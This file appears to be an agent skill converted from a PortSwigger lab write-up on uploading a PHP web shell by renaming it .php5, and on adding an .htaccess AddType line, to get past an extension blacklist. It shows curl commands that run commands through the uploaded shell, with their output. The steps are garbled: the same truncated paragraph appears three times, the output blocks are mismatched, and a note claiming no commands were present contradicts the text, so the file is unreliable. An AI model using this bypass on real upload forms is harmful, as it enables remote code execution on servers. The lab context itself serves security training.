---
id: challenge-web-shell-upload-via-extension-blacklist-bypass-fee751
name: Web shell upload via extension blacklist bypass
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Web shell upload via extension blacklist bypass! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆
category: web
triggers: [web shell upload via extension blacklist bypass, general, unknown, web, shell, upload, extension, blacklist, bypass]
tools: [burpsuite, curl, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-7f0f70c6d52a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Web shell upload via extension blacklist bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-7f0f70c6d52a.json` (`TECH-3B050B6B196187FE`)
**Source validation:** `imported`

## When to use

- Web shell upload via extension blacklist bypass
- general
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so AddType application/x-httpd-php .php ... AddType application/x-httpd-php .php5 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2] └─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### 2. Exploitation (command 2)

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2] └─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id"

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so AddType application/x-httpd-php .php ... AddType application/x-httpd-php .php5 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2] └─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

### 3. Exploitation (command 3)

Home page: Login as user wiener: In the previous labs, we found the image upload function is vulnerable. Let's try to upload a PHP web shell, and intercept the request via Burp Suite: When we clicked the Upload button, it'll send a POST request to /my-account/avatar. Let's forward that request: Hmm... php files are not allowed. To bypass this, we can rename the file extension to .php5. This extension tells the web server to use PHP version 5. We've successfully uploaded the web shell! Can we exe Documented artifact: ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-4] └─# echo "AddType application/x-httpd-php .php5" > .htaccess

**Expected:** LoadModule php_module /usr/lib/apache2/modules/libphp.so AddType application/x-httpd-php .php ... AddType application/x-httpd-php .php5 ... ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/File-Upload-Vulnerabilities/FUV-2] └─# curl https://0a7e00e604ca24d3c074863600320039.web-security-academy.net/files/avatars/webshell.php5 --get --data-urlencode "cmd=id" uid=12002(carlos) gid=12002(carlos) groups=12002(carlos)

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
